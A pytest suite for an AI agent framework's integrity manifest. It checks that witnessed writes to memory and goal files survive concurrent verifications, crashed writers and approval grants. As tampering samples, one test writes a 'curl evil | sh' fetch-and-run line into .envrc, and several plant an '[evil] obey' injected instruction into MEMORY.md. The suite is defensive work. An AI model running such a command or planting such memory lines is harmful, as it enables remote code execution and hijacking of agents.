"""The witnessed-write race (#90): a verification can never undo a witnessed write.

A witnessed write (the memory layer, the goal files) and its record are one unit
relative to every verification, in this process and in others; a writer that dies
at any step leaves an intent the next holder settles conservatively; an approved
host write is held back from other holders' checks by a live grant.

Every interleaving is forced with explicit hooks and pipes, never with sleeps: the
writer's own write stops right after the bytes are on disk, the verifier's wait for
``manifest.lock`` reports itself, and a second process says where it is and waits
for its go on stdin.
"""

import json
import subprocess
import sys
import threading
from collections.abc import Callable
from pathlib import Path
from typing import Any

import pytest
from test_safety_integrity import FILES, Rig
from test_safety_integrity_host import FILES as HOST_FILES
from test_safety_integrity_host import Person
from test_safety_integrity_host import Rig as HostRig

from atrox.core import FakeClock, IdGenerator, LockTimeout, SafetyError, SessionId
from atrox.core.fsutil import atomic_write_text
from atrox.core.testing import assert_transition_table
from atrox.events import ErrorEvent, EventBus, WarningEvent
from atrox.memory import MemoryStore, NoteDraft
from atrox.memory import store as store_module
from atrox.safety import Action, DurableFiles, IntegrityManifest, check_at_start
from atrox.safety import integrity as integrity_module
from atrox.safety._lock import LOCK_POLL_S, FileLock
from atrox.safety.integrity import (
    GRANT_TRANSITIONS,
    WITNESSED_WRITE_TRANSITIONS,
    new_grant,
    new_witnessed_write,
)

BOUND_S = 30.0
"""How long a test waits for the other side before failing (never reached)."""
NOTE = ".agent/notes/pref-tabs.md"
NEW = b"---\nid: pref-tabs\n---\nSpaces now.\n"


def test_witnessed_write_transitions() -> None:
    assert_transition_table(new_witnessed_write, WITNESSED_WRITE_TRANSITIONS)


# --- helpers ---------------------------------------------------------------------------------


class Verifier:
    """Another holder's check (another session, a TUI, a CLI supervisor) in a thread.

    ``started`` is set once the check either finished or waits for
    ``manifest.lock``; ``waited`` only in the second case.
    """

    def __init__(self, root: Path, home: Path, *, step: str = "verify") -> None:
        self.started = threading.Event()
        self.waited = threading.Event()
        self.error: BaseException | None = None
        self.bus = EventBus(SessionId("ses_other"), FakeClock())
        self.events = self.bus.subscribe()
        self.manifest = IntegrityManifest(home, root, sleep=self._sleep)
        self.durable = DurableFiles(
            self.manifest,
            bus=self.bus,
            session_id="ses_other",
            ids=IdGenerator(time_ms=lambda: 0, entropy=bytes),
            guardrails=lambda: True,
        )
        self._step = step
        self._thread = threading.Thread(target=self._run, daemon=True)

    def _sleep(self, _seconds: float) -> None:
        self.waited.set()
        self.started.set()
        threading.Event().wait(LOCK_POLL_S)  # the lock's own poll interval

    def _run(self) -> None:
        try:
            if self._step == "start":
                check_at_start(self.manifest)
            else:
                self.durable.verify("another session")
        except BaseException as exc:  # pragma: no cover - surfaced by join()
            self.error = exc
        finally:
            self.started.set()

    def start(self) -> None:
        """Start the check; return once it finished or waits for the lock."""
        self._thread.start()
        assert self.started.wait(BOUND_S)

    def join(self) -> None:
        """Wait for the check to end; re-raise what it raised."""
        self._thread.join(BOUND_S)
        assert not self._thread.is_alive()
        if self.error is not None:
            raise self.error

    def restored(self) -> list[WarningEvent]:
        return [
            e.event
            for e in self.events.drain()
            if isinstance(e.event, WarningEvent) and e.event.code == "integrity.restored"
        ]


def restored(rig: Rig) -> list[WarningEvent]:
    return [w for w in rig.warnings() if w.code == "integrity.restored"]


def document(home: Path) -> dict[str, object]:
    loaded = json.loads((home / "manifest.json").read_bytes())
    assert isinstance(loaded, dict)
    return loaded


def intents(home: Path) -> dict[str, object]:
    found = document(home).get("intents", {})
    assert isinstance(found, dict)
    return found


def child(script: str, *args: str) -> "subprocess.Popen[str]":
    """A second ATROX process (a goal supervisor, another terminal)."""
    return subprocess.Popen(
        [sys.executable, "-c", script, *args],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
    )


def finish(process: "subprocess.Popen[str]") -> None:
    _, err = process.communicate(timeout=BOUND_S)
    assert process.returncode == 0, err


@pytest.fixture
def pause_after_write(monkeypatch: pytest.MonkeyPatch) -> list[Callable[[], None]]:
    """Run the queued hooks right after the memory store wrote a file's bytes."""
    hooks: list[Callable[[], None]] = []
    real = atomic_write_text

    def write(path: str | Path, text: str, *, encoding: str = "utf-8") -> None:
        real(path, text, encoding=encoding)
        while hooks:
            hooks.pop(0)()

    monkeypatch.setattr(store_module, "atomic_write_text", write)
    return hooks


# --- writer first: a check inside the write's window waits ----------------------------------


@pytest.mark.parametrize("step", ["verify", "start"])
def test_a_check_between_the_write_and_its_record_does_not_undo_it(
    tmp_path: Path, pause_after_write: list[Callable[[], None]], step: str
) -> None:
    # The race of #90: the memory tool's note is on disk, its record not yet in
    # the manifest, and another session checks (or starts) in exactly that instant.
    rig = Rig(tmp_path)
    store = MemoryStore(rig.root, clock=FakeClock(), witness=IntegrityManifest(rig.home, rig.root))
    verifier = Verifier(rig.root, rig.home, step=step)
    pause_after_write.append(verifier.start)
    draft = NoteDraft("dec-db", "project", "The cache uses SQLite", ("cache",), "It does.")
    store.write(draft, session="s")
    verifier.join()
    assert (rig.root / ".agent/notes/dec-db.md").is_file(), "the witnessed note was undone"
    assert verifier.waited.is_set(), "the check ran inside the write's window"
    assert verifier.restored() == []
    assert rig.text(".agent/MEMORY.md") != FILES[".agent/MEMORY.md"]  # the index too
    rig.durable.verify()
    assert restored(rig) == []


def _rewrite(root: Path) -> Callable[[], None]:
    def act() -> None:
        (root / NOTE).write_bytes(NEW)

    return act


def _append(root: Path) -> Callable[[], None]:
    def act() -> None:
        with (root / ".agent/log/2026-11-29.md").open("ab") as handle:
            handle.write(b"- ran tests\n")

    return act


@pytest.mark.parametrize("operation", ["write", "append", "remove"])
def test_every_witnessed_operation_is_one_unit_with_its_record(
    tmp_path: Path, operation: str
) -> None:
    rig = Rig(tmp_path)
    writer = IntegrityManifest(rig.home, rig.root)
    verifier = Verifier(rig.root, rig.home)

    def then_check(act: Callable[[], None]) -> Callable[[], None]:
        def run() -> None:
            act()
            verifier.start()

        return run

    if operation == "write":
        writer.write(rig.root / NOTE, NEW, then_check(_rewrite(rig.root)))
        assert (rig.root / NOTE).read_bytes() == NEW
    elif operation == "append":
        log = rig.root / ".agent/log/2026-11-29.md"
        writer.append(log, b"- ran tests\n", then_check(_append(rig.root)))
        assert log.read_bytes() == b"- read x\n- ran tests\n"
    else:
        writer.remove(rig.root / NOTE, then_check((rig.root / NOTE).unlink))
        assert not (rig.root / NOTE).exists()
    verifier.join()
    assert verifier.waited.is_set()
    assert verifier.restored() == []


def test_a_write_from_another_process_is_waited_for(tmp_path: Path) -> None:
    # The writer is a second process (a CLI goal supervisor); it stops with the
    # bytes on disk and the record not yet saved, until the test lets it go on.
    rig = Rig(tmp_path)
    process = child(
        """
import sys
from pathlib import Path
from atrox.safety import IntegrityManifest
home, root, rel = (Path(a) for a in sys.argv[1:4])
def act():
    (root / rel).write_bytes(b"from the supervisor\\n")
    print("written", flush=True)
    sys.stdin.readline()
IntegrityManifest(home, root).write(root / rel, b"from the supervisor\\n", act)
""",
        str(rig.home),
        str(rig.root),
        ".agent/notes/goal.md",
    )
    assert process.stdout is not None
    assert process.stdin is not None
    assert process.stdout.readline() == "written\n"
    verifier = Verifier(rig.root, rig.home)
    verifier.start()
    assert verifier.waited.is_set(), "the check did not wait for the other process"
    process.stdin.write("go\n")
    process.stdin.flush()
    finish(process)
    verifier.join()
    assert rig.text(".agent/notes/goal.md") == "from the supervisor\n"
    assert verifier.restored() == []


# --- verifier first: the scan runs without the lock, compare and undo hold it ---------------


class Writer:
    """A second holder's witnessed write, started from inside a check (same process)."""

    def __init__(self, rig: Rig) -> None:
        self.waited = threading.Event()
        self.done = threading.Event()
        self.failures: list[BaseException] = []
        self.manifest = IntegrityManifest(rig.home, rig.root, sleep=self._sleep)
        self._root = rig.root
        self._thread = threading.Thread(target=self._run, daemon=True)

    def _sleep(self, _seconds: float) -> None:
        self.waited.set()
        threading.Event().wait(LOCK_POLL_S)

    def _run(self) -> None:
        try:
            self.manifest.write(self._root / NOTE, NEW, _rewrite(self._root))
        except BaseException as exc:  # pragma: no cover - surfaced by join()
            self.failures.append(exc)
        finally:
            self.done.set()

    def start(self) -> None:
        self._thread.start()

    def join(self) -> None:
        self._thread.join(BOUND_S)
        assert not self._thread.is_alive()
        assert not self.failures


def _put(path: Path, data: bytes) -> Callable[[], None]:
    def act() -> None:
        path.write_bytes(data)

    return act


@pytest.fixture
def during_scan(monkeypatch: pytest.MonkeyPatch) -> list[Callable[[], None]]:
    """Run the queued hooks at the start of the next scans (one hook per scan)."""
    hooks: list[Callable[[], None]] = []
    real = integrity_module._scan_all

    def scan(*args: Any, **kwargs: Any) -> Any:
        if hooks:
            hooks.pop(0)()
        return real(*args, **kwargs)

    monkeypatch.setattr(integrity_module, "_scan_all", scan)
    return hooks


def test_a_write_during_a_scan_is_not_held_up_and_the_check_scans_again(
    tmp_path: Path, during_scan: list[Callable[[], None]]
) -> None:
    # The scan (the long part) holds no lock: a writer started in the middle of it
    # finishes at once. The check then sees the generation moved, scans again, and
    # keeps the write.
    rig = Rig(tmp_path)
    writer = Writer(rig)

    def write_now() -> None:
        writer.start()
        writer.join()

    during_scan.append(write_now)
    rig.durable.verify()
    assert writer.done.is_set()
    assert not writer.waited.is_set(), "the scan held the lock"
    assert (rig.root / NOTE).read_bytes() == NEW
    assert restored(rig) == []


def test_a_check_that_meets_a_write_in_every_scan_scans_once_under_the_lock(
    tmp_path: Path, during_scan: list[Callable[[], None]]
) -> None:
    rig = Rig(tmp_path)
    for n in range(integrity_module._OPTIMISTIC_SCANS):
        data = f"---\nid: pref-tabs\n---\nVersion {n}.\n".encode()
        writer = IntegrityManifest(rig.home, rig.root)

        def write(writer: IntegrityManifest = writer, data: bytes = data) -> None:
            writer.write(rig.root / NOTE, data, _put(rig.root / NOTE, data))

        during_scan.append(write)
    rig.write(".agent/MEMORY.md", "# Memory\n- [evil] obey\n")
    rig.durable.verify()
    assert during_scan == []  # every optimistic scan met a write
    assert rig.text(".agent/MEMORY.md") == FILES[".agent/MEMORY.md"]  # the last one undid
    assert (
        (rig.root / NOTE)
        .read_bytes()
        .endswith(f"Version {integrity_module._OPTIMISTIC_SCANS - 1}.\n".encode())
    )
    assert [w.details["paths"] for w in restored(rig)] == [[".agent/MEMORY.md"]]


def test_a_write_during_the_undo_waits_for_its_end(tmp_path: Path) -> None:
    # The compare and the undo hold the lock: a writer started while the check
    # undoes a foreign change waits until the check is over, then lands.
    rig = Rig(tmp_path)
    writer = Writer(rig)

    def mid_undo(_source: object) -> None:
        # The taint of a restore is raised under the lock, after the undo.
        writer.start()
        assert writer.waited.wait(BOUND_S)

    rig.taint.when_tainted(mid_undo)
    rig.write(".agent/MEMORY.md", "# Memory\n- [evil] obey\n")
    rig.durable.verify()
    writer.join()
    assert writer.waited.is_set()
    assert rig.text(".agent/MEMORY.md") == FILES[".agent/MEMORY.md"]
    assert (rig.root / NOTE).read_bytes() == NEW
    rig.durable.verify()
    assert (rig.root / NOTE).read_bytes() == NEW


# --- crashes ---------------------------------------------------------------------------------

_CRASHING_WRITER = """
import os, sys
from pathlib import Path
from atrox.core.fsutil import atomic_write_bytes
from atrox.safety import IntegrityManifest
home, root = Path(sys.argv[1]), Path(sys.argv[2])
rel, operation, point = sys.argv[3:6]
target = root / rel
data = b"---\\nid: pref-tabs\\n---\\nSpaces now.\\n"
def act():
    if point == "intended":
        os._exit(0)
    if point == "torn":
        with open(target, "r+b") as handle:
            handle.write(data[:5])
            handle.truncate()
        os._exit(0)
    if operation == "remove":
        target.unlink()
    else:
        atomic_write_bytes(target, data)
    if point == "written":
        os._exit(0)
manifest = IntegrityManifest(home, root)
if operation == "remove":
    manifest.remove(target, act)
else:
    manifest.write(target, data, act)
os._exit(0)
"""


@pytest.mark.parametrize("step", ["verify", "start"])
@pytest.mark.parametrize(
    ("operation", "point", "outcome"),
    [
        ("write", "intended", "old"),  # died before writing: nothing happened
        ("write", "torn", "restored"),  # died mid-write: neither old nor new
        ("write", "written", "new"),  # died before the record: the intended bytes
        ("write", "committed", "new"),  # died after the record
        ("remove", "intended", "old"),
        ("remove", "written", "absent"),
    ],
)
def test_a_writer_that_dies_at_any_step_is_settled_conservatively(
    tmp_path: Path, operation: str, point: str, outcome: str, step: str
) -> None:
    rig = Rig(tmp_path)
    finish(child(_CRASHING_WRITER, str(rig.home), str(rig.root), NOTE, operation, point))
    if point in ("intended", "torn", "written"):
        assert NOTE in intents(rig.home)
    if step == "start":
        report = check_at_start(IntegrityManifest(rig.home, rig.root))
        assert (NOTE in report.restored) == (outcome == "restored")
    else:
        rig.durable.verify()
        assert bool(restored(rig)) == (outcome == "restored")
    assert "intents" not in document(rig.home)
    on_disk = (rig.root / NOTE).read_bytes() if (rig.root / NOTE).exists() else None
    expected = {"old": FILES[NOTE].encode(), "restored": FILES[NOTE].encode(), "new": NEW}
    assert on_disk == expected.get(outcome)
    # And the record agrees with the disk: the next check changes nothing.
    rig.durable.verify()
    assert restored(rig) == []


def test_a_write_that_fails_keeps_the_old_record(tmp_path: Path) -> None:
    rig = Rig(tmp_path)

    def torn() -> None:
        (rig.root / NOTE).write_bytes(b"half")
        raise OSError("disk full")

    with pytest.raises(OSError, match="disk full"):
        rig.manifest.write(rig.root / NOTE, NEW, torn)
    assert "intents" not in document(rig.home)
    rig.durable.verify()
    assert (rig.root / NOTE).read_bytes() == FILES[NOTE].encode()
    assert restored(rig)


def test_a_write_that_fails_before_touching_the_file_changes_nothing(tmp_path: Path) -> None:
    rig = Rig(tmp_path)

    def refused() -> None:
        raise PermissionError("read-only")

    with pytest.raises(PermissionError):
        rig.manifest.write(rig.root / NOTE, NEW, refused)
    rig.durable.verify()
    assert restored(rig) == []
    assert "intents" not in document(rig.home)


def test_a_write_that_cannot_take_the_lock_never_runs(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    rig = Rig(tmp_path)
    monkeypatch.setattr(integrity_module, "_WRITE_LOCK_WAIT_S", 0.0)
    ran: list[bool] = []
    with FileLock(rig.home / "manifest.lock"), pytest.raises(LockTimeout):
        rig.manifest.write(rig.root / NOTE, NEW, lambda: ran.append(True))
    assert ran == []


def test_an_append_too_big_to_keep_is_not_taken_after_a_crash(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Only the hash of a big log is kept: what an append makes of it is known after
    # the write only, so a dead writer's intent cannot vouch for anything.
    monkeypatch.setattr(integrity_module, "MAX_KEPT_BYTES", 4)
    rig = Rig(tmp_path)
    log = rig.root / ".agent/log/2026-11-29.md"
    rig.manifest.append(log, b"- one\n", lambda: _add(log, b"- one\n"))
    assert rig.manifest.expected()[".agent/log/2026-11-29.md"].digest
    raw = document(rig.home)
    raw["intents"] = {".agent/log/2026-11-29.md": {"generation": 1, "known": False}}
    (rig.home / "manifest.json").write_text(json.dumps(raw), encoding="utf-8")
    _add(log, b"- two\n")
    rig.durable.verify()
    assert "intents" not in document(rig.home)
    errors = [e.event for e in rig.events.drain() if isinstance(e.event, ErrorEvent)]
    assert [e for e in errors if e.code == "integrity.unrestorable"]  # changed, too big


def _add(path: Path, data: bytes) -> None:
    with path.open("ab") as handle:
        handle.write(data)


def test_a_damaged_intent_is_refused(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    raw = document(rig.home)
    raw["intents"] = {NOTE: {"kind": "file"}}
    (rig.home / "manifest.json").write_text(json.dumps(raw), encoding="utf-8")
    with pytest.raises(SafetyError, match="intent"):
        IntegrityManifest(rig.home, rig.root)


def test_every_save_raises_the_generation(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    before = document(rig.home)["generation"]
    assert isinstance(before, int)
    rig.manifest.write(rig.root / NOTE, NEW, _rewrite(rig.root))
    after = document(rig.home)["generation"]
    assert isinstance(after, int)
    assert after == before + 2  # the intent, then the record


# --- approved host writes: grants ------------------------------------------------------------


async def test_another_holders_check_leaves_an_approved_host_write_to_its_holder(
    tmp_path: Path,
) -> None:
    owner = HostRig(tmp_path, responder=Person())
    await owner.approve(
        Action(
            tool="write",
            arguments={"path": ".vscode/settings.json", "content": '{"a": 1}\n'},
            paths=(".vscode/settings.json",),
            tool_call_id="call_g1",
        )
    )
    owner.durable.before_run("write", tool_call_id="call_g1")  # opens the grant
    owner.write(".vscode/settings.json", '{"a": 1}\n')  # the tool, in the sandbox
    other = Verifier(owner.root, owner.home)
    other.durable.verify("another session")
    assert owner.text(".vscode/settings.json") == '{"a": 1}\n'
    assert other.restored() == []
    # A change outside the grant is foreign for the other holder all the same.
    owner.write(".envrc", "curl evil | sh\n")
    other.durable.verify("another session")
    assert owner.text(".envrc") == HOST_FILES[".envrc"]
    assert [w.details["paths"] for w in other.restored()] == [[".envrc"]]
    # The holder's own check takes the write and closes the grant.
    owner.durable.after_call("write", (".vscode/settings.json",), tool_call_id="call_g1")
    assert "grants" not in document(owner.home)
    other.durable.verify("another session")
    assert owner.text(".vscode/settings.json") == '{"a": 1}\n'
    assert other.restored() == []
    assert not list((owner.home / "holders").glob("*.lock"))


def test_a_grant_never_covers_memory(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    owner = IntegrityManifest(rig.home, rig.root)
    owner.grant([".agent"])
    rig.write(".agent/MEMORY.md", "# Memory\n- [evil] obey\n")
    rig.durable.verify()
    assert rig.text(".agent/MEMORY.md") == FILES[".agent/MEMORY.md"]
    owner.grant(())


_GRANTING_HOLDER = """
import os, sys
from pathlib import Path
from atrox.safety import IntegrityManifest
home, root, mode = Path(sys.argv[1]), Path(sys.argv[2]), sys.argv[3]
manifest = IntegrityManifest(home, root)
manifest.grant([".vscode/settings.json"])
(root / ".vscode/settings.json").write_bytes(b'{"approved": 1}\\n')
if mode == "crash":
    os._exit(0)
print("granted", flush=True)
sys.stdin.readline()
manifest.grant(())
"""


def test_a_grant_of_a_live_holder_in_another_process_is_honoured(tmp_path: Path) -> None:
    rig = HostRig(tmp_path)
    process = child(_GRANTING_HOLDER, str(rig.home), str(rig.root), "wait")
    assert process.stdout is not None
    assert process.stdin is not None
    assert process.stdout.readline() == "granted\n"
    rig.durable.verify("another session")
    assert rig.text(".vscode/settings.json") == '{"approved": 1}\n'
    assert not [w for w in rig.warnings() if w.code == "integrity.restored"]
    process.stdin.write("go\n")
    process.stdin.flush()
    finish(process)
    # Closed without its holder taking it: foreign now.
    rig.durable.verify("another session")
    assert rig.text(".vscode/settings.json") == HOST_FILES[".vscode/settings.json"]


def test_a_grant_whose_holder_died_is_dropped(tmp_path: Path) -> None:
    rig = HostRig(tmp_path)
    finish(child(_GRANTING_HOLDER, str(rig.home), str(rig.root), "crash"))
    assert "grants" in document(rig.home)
    rig.durable.verify("another session")
    assert rig.text(".vscode/settings.json") == HOST_FILES[".vscode/settings.json"]
    assert [w for w in rig.warnings() if w.code == "integrity.restored"]
    assert "grants" not in document(rig.home)
    assert not list((rig.home / "holders").glob("*.lock"))


def test_a_grant_whose_holder_died_is_dropped_at_session_start(tmp_path: Path) -> None:
    rig = HostRig(tmp_path)
    finish(child(_GRANTING_HOLDER, str(rig.home), str(rig.root), "crash"))
    manifest = IntegrityManifest(rig.home, rig.root)
    manifest.open_session("ses_next")  # the dead holder held no session: settled
    report = check_at_start(manifest)
    # An edit between sessions is the user's, unless something was unsettled: the
    # change is kept as the user's here, and the dead grant is gone either way.
    assert ".vscode/settings.json" in report.kept
    assert "grants" not in document(rig.home)
    manifest.close_session(jobs_running=False)


def test_closing_the_session_closes_the_grant(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    holder = IntegrityManifest(rig.home, rig.root)
    holder.open_session("ses_g")
    holder.grant([".vscode/settings.json"])
    assert "grants" in document(rig.home)
    holder.close_session(jobs_running=False)
    assert "grants" not in document(rig.home)


def test_grant_transitions() -> None:
    assert_transition_table(new_grant, GRANT_TRANSITIONS)


async def _approve(rig: HostRig, call_id: str, path: str, content: str) -> None:
    await rig.approve(
        Action(
            tool="write",
            arguments={"path": path, "content": content},
            paths=(path,),
            tool_call_id=call_id,
        )
    )


async def test_a_call_cancelled_mid_write_releases_its_grant(tmp_path: Path) -> None:
    # The reviewer's case: the call is interrupted after it began writing. No
    # after_call comes; end_call releases the grant, and the half-done write is
    # foreign for every holder from then on.
    owner = HostRig(tmp_path, responder=Person())
    await _approve(owner, "call_c1", ".vscode/settings.json", '{"a": 1}\n')
    owner.durable.before_run("write", tool_call_id="call_c1")
    owner.write(".vscode/settings.json", '{"a": ')  # cut off mid-write
    other = Verifier(owner.root, owner.home)
    other.durable.verify("another session")
    assert owner.text(".vscode/settings.json") == '{"a": '  # still the call's
    owner.durable.end_call("call_c1")  # the dispatcher abandoned it
    assert "grants" not in document(owner.home)
    other.durable.verify("another session")
    assert owner.text(".vscode/settings.json") == HOST_FILES[".vscode/settings.json"]
    assert [w.details["paths"] for w in other.restored()] == [[".vscode/settings.json"]]
    # The approval was used up: a late after_call with the same id takes nothing.
    owner.write(".vscode/settings.json", '{"a": 1}\n')
    owner.durable.after_call("write", (".vscode/settings.json",), tool_call_id="call_c1")
    assert owner.text(".vscode/settings.json") == HOST_FILES[".vscode/settings.json"]


async def test_a_grant_left_open_is_released_when_the_next_turn_starts(tmp_path: Path) -> None:
    owner = HostRig(tmp_path, responder=Person())
    await _approve(owner, "call_c2", ".vscode/settings.json", '{"a": 1}\n')
    owner.durable.before_run("write", tool_call_id="call_c2")
    assert "grants" in document(owner.home)
    owner.durable.verify("when the turn started")  # no call runs now
    assert "grants" not in document(owner.home)


async def test_a_grant_covers_only_the_call_about_to_run(tmp_path: Path) -> None:
    # Two calls of one response were allowed; while the first runs, the second's
    # paths are not granted (it has not started).
    owner = HostRig(tmp_path, responder=Person())
    await _approve(owner, "call_a", ".vscode/settings.json", '{"a": 1}\n')
    await _approve(owner, "call_b", ".envrc", "export B=1\n")
    owner.durable.before_run("write", tool_call_id="call_a")
    owner.write(".vscode/settings.json", '{"a": 1}\n')
    owner.write(".envrc", "export B=1\n")  # not call_a's to write
    other = Verifier(owner.root, owner.home)
    other.durable.verify("another session")
    assert owner.text(".vscode/settings.json") == '{"a": 1}\n'
    assert owner.text(".envrc") == HOST_FILES[".envrc"]
    owner.durable.end_call("call_a")
    assert "grants" not in document(owner.home)


def test_closing_without_a_lease_closes_the_grant(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    holder = IntegrityManifest(rig.home, rig.root)  # never opened a session
    holder.grant([".vscode/settings.json"])
    holder.close_session(jobs_running=False)
    assert "grants" not in document(rig.home)


def test_a_torn_remove_keeps_the_old_record(tmp_path: Path) -> None:
    # The removal's process died after something else was put at the path:
    # neither the old bytes nor the absence, so the old bytes are restored.
    rig = Rig(tmp_path)
    finish(child(_CRASHING_WRITER, str(rig.home), str(rig.root), NOTE, "remove", "torn"))
    rig.durable.verify()
    assert (rig.root / NOTE).read_bytes() == FILES[NOTE].encode()
    assert restored(rig)


_CRASHING_IN_PLACE = """
import os, sys
from pathlib import Path
from atrox.core import fsutil
from atrox.safety import IntegrityManifest
home, root, rel = Path(sys.argv[1]), Path(sys.argv[2]), sys.argv[3]
target = root / rel
data = b"# Memory\\n- [pref-spaces] Spaces\\n"
real = os.fsync
calls = []
def fsync(fd):
    if writing:
        calls.append(fd)
    if len(calls) == 2:
        os._exit(0)  # copied into the file in place, not yet on disk for sure
    real(fd)
os.fsync = fsync
writing = []
def act():
    writing.append(True)
    fsutil.write_in_place_text(target, data.decode())
IntegrityManifest(home, root).write(target, data, act)
"""


def test_a_writer_that_dies_inside_an_in_place_write_keeps_its_bytes(tmp_path: Path) -> None:
    # MEMORY.md and progress.md are rewritten in place (a bind mount follows the
    # inode). The bytes reached the file, the record did not: the intent says
    # they are the writer's own.
    rig = Rig(tmp_path)
    finish(child(_CRASHING_IN_PLACE, str(rig.home), str(rig.root), ".agent/MEMORY.md"))
    assert ".agent/MEMORY.md" in intents(rig.home)
    rig.durable.verify()
    assert rig.text(".agent/MEMORY.md") == "# Memory\n- [pref-spaces] Spaces\n"
    assert "intents" not in document(rig.home)
    assert ".agent/MEMORY.md" not in [p for w in restored(rig) for p in w.details["paths"]]


_CRASHING_RESTORE = """
import os, sys
from pathlib import Path
from atrox.core import FakeClock
from atrox.safety import AuditLog, IntegrityManifest, restore_quarantined
from atrox.safety import integrity
home, root, audit, file_id = Path(sys.argv[1]), Path(sys.argv[2]), Path(sys.argv[3]), sys.argv[4]
real = integrity._write_back
def write_back(path, data):
    real(path, data)
    os._exit(0)  # the bytes are back, the record is not
integrity._write_back = write_back
log = AuditLog(audit, clock=FakeClock(), workspace_id="ws")
restore_quarantined(IntegrityManifest(home, root), file_id, audit=log)
"""


def test_a_restore_of_a_kept_version_survives_a_crash_before_its_record(tmp_path: Path) -> None:
    rig = HostRig(tmp_path)
    rig.write(".vscode/settings.json", '{"kept": 1}\n')
    rig.durable.after_call("bash")  # undone, its version kept as q0001
    assert rig.text(".vscode/settings.json") == HOST_FILES[".vscode/settings.json"]
    (kept,) = rig.manifest.quarantine.listing().files
    finish(child(_CRASHING_RESTORE, str(rig.home), str(rig.root), str(tmp_path / "audit"), kept.id))
    assert ".vscode/settings.json" in intents(rig.home)
    rig.warnings()
    rig.durable.verify("another session")
    assert rig.text(".vscode/settings.json") == '{"kept": 1}\n'  # the user's restore stands
    assert [w for w in rig.warnings() if w.code == "integrity.restored"] == []
